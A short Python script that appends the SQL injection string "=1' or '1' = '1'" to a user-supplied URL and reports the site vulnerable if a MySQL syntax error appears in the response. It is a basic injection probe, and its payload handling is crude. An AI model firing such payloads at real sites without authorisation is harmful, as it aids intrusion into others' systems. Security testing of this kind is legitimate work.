import urllib.request
import urllib.parse

fullurl = input("Please specify the full vulnerable URL: ")

# Encode the payload to be included in the URL
payload = "=1' or '1' = '1'"
encoded_payload = urllib.parse.quote(payload)

# Check if the URL already contains a query string
if '?' in fullurl:
    vulnerable_url = fullurl + encoded_payload
else:
    vulnerable_url = fullurl + '?' + encoded_payload

try:
    resp = urllib.request.urlopen(vulnerable_url)
    body = resp.read()
    fullbody = body.decode('utf-8')

    if "You have an error in your SQL syntax" in fullbody:
        print("The website is classic SQL injection vulnerable!")
    else:
        print("The website is not classic SQL injection vulnerable!")

except urllib.error.HTTPError as e:
    print("HTTP error occurred:", e)
except urllib.error.URLError as e:
    print("URL error occurred:", e)
except Exception as e:
    print("An error occurred:", e)

input("Press Enter to close...")
